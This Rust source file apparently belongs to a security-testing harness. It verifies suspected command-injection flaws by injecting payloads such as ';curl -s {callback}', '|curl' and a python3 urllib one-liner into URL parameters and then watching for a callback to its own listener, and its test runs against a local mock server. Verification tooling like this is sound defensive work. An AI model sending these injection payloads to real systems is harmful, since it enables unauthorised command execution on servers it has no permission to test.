use std::time::Duration;

use async_trait::async_trait;

use harness_core::ledger::{local_probe_marker, Ledger};
use harness_core::tool::VulnClass;

use crate::auth::REQUEST_TIMEOUT;
use crate::callback::CallbackListener;
use crate::engine::{Candidate, TargetContext, Verifier};
use crate::error::VerifyError;
use crate::proof::{ProofArtifact, ProofKind, Verdict};

const CALLBACK_TIMEOUT: Duration = Duration::from_secs(10);
const PER_PROBE_WAIT: Duration = Duration::from_millis(750);
const MAX_PARAM_KEYS: usize = 3;
const DEFAULT_KEYS: [&str; 3] = ["cmd", "host", "ip"];

fn injection_payloads(callback: &str) -> Vec<String> {
    vec![
        format!(";curl -s {callback}"),
        format!("|curl -s {callback}"),
        format!("&&curl -s {callback}"),
        format!(";python3 -c 'import urllib.request;urllib.request.urlopen(\"{callback}\")'"),
    ]
}

fn encode(value: &str) -> String {
    url::form_urlencoded::byte_serialize(value.as_bytes()).collect()
}

fn probe_urls(base: &str, path: &str, callback: &str) -> Vec<(String, String)> {
    let (route, query) = match path.split_once('?') {
        Some((route, query)) => (route, query),
        None => (path, ""),
    };

    let mut keys: Vec<String> = query
        .split('&')
        .filter_map(|pair| pair.split_once('=').map(|(key, _)| key.to_string()))
        .collect();
    if keys.is_empty() {
        keys = DEFAULT_KEYS.iter().map(|key| key.to_string()).collect();
    }
    keys.truncate(MAX_PARAM_KEYS);

    let mut probes = Vec::new();
    for key in keys {
        for payload in injection_payloads(callback) {
            probes.push((
                format!("{base}{route}?{key}={}", encode(&payload)),
                format!("{key}={payload}"),
            ));
        }
    }
    probes
}

pub struct CodeExecVerifier {
    client: reqwest::Client,
    timeout: Duration,
    ledger: Option<Ledger>,
}

impl Default for CodeExecVerifier {
    fn default() -> Self {
        Self::new()
    }
}

impl CodeExecVerifier {
    pub fn new() -> Self {
        Self {
            client: reqwest::Client::builder()
                .no_proxy()
                .build()
                .unwrap_or_else(|_| reqwest::Client::new()),
            timeout: CALLBACK_TIMEOUT,
            ledger: None,
        }
    }

    pub fn with_timeout(mut self, timeout: Duration) -> Self {
        self.timeout = timeout;
        self
    }

    pub fn with_ledger(mut self, ledger: Ledger) -> Self {
        self.ledger = Some(ledger);
        self
    }

    async fn allocate_marker(&self, kind: &str) -> Result<String, VerifyError> {
        match &self.ledger {
            Some(ledger) => ledger.allocate_probe_marker(kind).await.map_err(|err| {
                VerifyError::Response(format!("probe marker allocation failed: {err}"))
            }),
            None => Ok(local_probe_marker()),
        }
    }
}

#[async_trait]
impl Verifier for CodeExecVerifier {
    fn supports(&self, class: VulnClass) -> bool {
        class == VulnClass::Rce
    }

    async fn verify(
        &self,
        target: &TargetContext,
        candidate: &Candidate,
    ) -> Result<Option<Verdict>, VerifyError> {
        let listener = CallbackListener::start().await?;
        let token = self.allocate_marker("code_exec_nonce").await?;
        let control = self.allocate_marker("code_exec_control").await?;
        if let Some(ledger) = &self.ledger {
            for marker in [&token, &control] {
                let tracked = ledger.probe_marker_tracked(marker).await.map_err(|err| {
                    VerifyError::Response(format!("probe marker check failed: {err}"))
                })?;
                if !tracked {
                    tracing::warn!(marker = %marker, "rejecting untracked probe marker");
                    return Ok(Some(Verdict::rejected(
                        "probe marker was not allocated in the ledger".to_string(),
                    )));
                }
            }
        }
        let callback = listener.url(target.callback_host(), &token);

        let base = target.base_url().trim_end_matches('/');
        let path = candidate.template()?.path;

        let mut probes = Vec::new();
        let mut hit = None;
        for (url, label) in probe_urls(base, &path, &callback) {
            let header_timeout = REQUEST_TIMEOUT.min(crate::http::HEADER_TIMEOUT);
            match tokio::time::timeout(
                header_timeout,
                self.client.get(&url).timeout(header_timeout).send(),
            )
            .await
            {
                Ok(Ok(response)) => {
                    probes.push(format!("GET {label} -> HTTP {}", response.status()))
                }
                Ok(Err(err)) if err.is_timeout() => {
                    return Ok(Some(Verdict::rejected(format!(
                        "tarpit_or_timeout: GET {label} timed out: {err}"
                    ))));
                }
                Err(_) => {
                    return Ok(Some(Verdict::rejected(format!(
                        "tarpit_or_timeout: GET {label} exceeded header timeout"
                    ))));
                }
                Ok(Err(err)) => probes.push(format!("GET {label} -> error {err}")),
            }

            if let Some(found) = listener.wait_for(&token, PER_PROBE_WAIT).await {
                hit = Some(found);
                break;
            }
        }

        if hit.is_none() {
            hit = listener.wait_for(&token, self.timeout).await;
        }

        let Some(hit) = hit else {
            return Ok(Some(Verdict::rejected(format!(
                "no command execution callback reached the verifier listener; probes: {}",
                probes.join("; ")
            ))));
        };
        if listener.saw(&control) {
            tracing::warn!(control = %control, "rejecting code execution with premature control probe marker");
            return Ok(Some(Verdict::rejected(
                "control token was requested before it was ever sent".to_string(),
            )));
        }

        let proof = ProofArtifact::new(
            ProofKind::CodeExec,
            format!(
                "command injection: the isolated target executed an injected payload and fetched {callback} from {} ({} {}); control token {control} was never requested; attempts: {}",
                hit.peer,
                hit.method,
                hit.path,
                probes.join("; ")
            ),
            vec![
                "Start a fresh isolated target container".to_string(),
                format!(
                    "Start a callback listener on the host and mint token {token} (control {control})"
                ),
                format!(
                    "Send a payload that runs `curl -s http://{}:{}/{token}` to the candidate parameter",
                    target.callback_host(),
                    listener.port
                ),
                format!("Observed {} {} from {}", hit.method, hit.path, hit.peer),
                format!("Candidate technique from the ledger: {}", candidate.technique),
            ],
        )?;
        Ok(Some(Verdict::Confirmed(proof)))
    }
}

#[cfg(test)]
mod tests {
    use std::net::SocketAddr;

    use axum::extract::{Query, State};
    use axum::routing::get;
    use axum::{Json, Router};
    use serde_json::{json, Value};

    use super::*;

    async fn run(Query(params): Query<Vec<(String, String)>>) -> Json<Value> {
        for (key, value) in params {
            if key == "cmd" {
                if let Some(url) = value.split_whitespace().last() {
                    let client = reqwest::Client::builder()
                        .no_proxy()
                        .build()
                        .unwrap_or_else(|_| reqwest::Client::new());
                    let _ = client.get(url).send().await;
                }
            }
        }
        Json(json!({ "status": "ok" }))
    }

    async fn safe(State(_): State<()>) -> Json<Value> {
        Json(json!({ "status": "ok" }))
    }

    async fn spawn(router: Router) -> String {
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr: SocketAddr = listener.local_addr().unwrap();
        tokio::spawn(async move {
            axum::serve(listener, router).await.unwrap();
        });
        format!("http://{addr}")
    }

    fn candidate(location: &str) -> Candidate {
        Candidate {
            target: "http://127.0.0.1".to_string(),
            location: location.to_string(),
            class: VulnClass::Rce,
            technique: "append a shell command to the ping parameter".to_string(),
            request: None,
            setup: None,
        }
    }

    #[tokio::test]
    async fn confirms_an_injected_command_that_calls_back() {
        let router = Router::new()
            .route("/run", get(run))
            .route("/safe", get(safe))
            .with_state(());
        let base = spawn(router).await;
        let verifier = CodeExecVerifier::new();

        let verdict = verifier
            .verify(
                &TargetContext::new(&base, None),
                &candidate("/run?cmd=localhost"),
            )
            .await
            .expect("verify")
            .expect("rce is supported");
        match verdict {
            Verdict::Confirmed(proof) => {
                assert_eq!(proof.kind, ProofKind::CodeExec);
                assert!(proof.evidence.contains("command injection"));
                assert!(proof.evidence.contains("control token"));
                assert!(proof.reproducible_steps.len() >= 5);
            }
            Verdict::Rejected { reason } => panic!("expected confirmation, got: {reason}"),
            other => panic!("unexpected verdict: {other:?}"),
        }

        let verdict = verifier
            .verify(
                &TargetContext::new(&base, None),
                &candidate("/safe?cmd=localhost"),
            )
            .await
            .expect("verify")
            .expect("rce is supported");
        assert!(
            matches!(verdict, Verdict::Rejected { .. }),
            "sanitised endpoint must be discarded, got {verdict:?}"
        );
    }
}
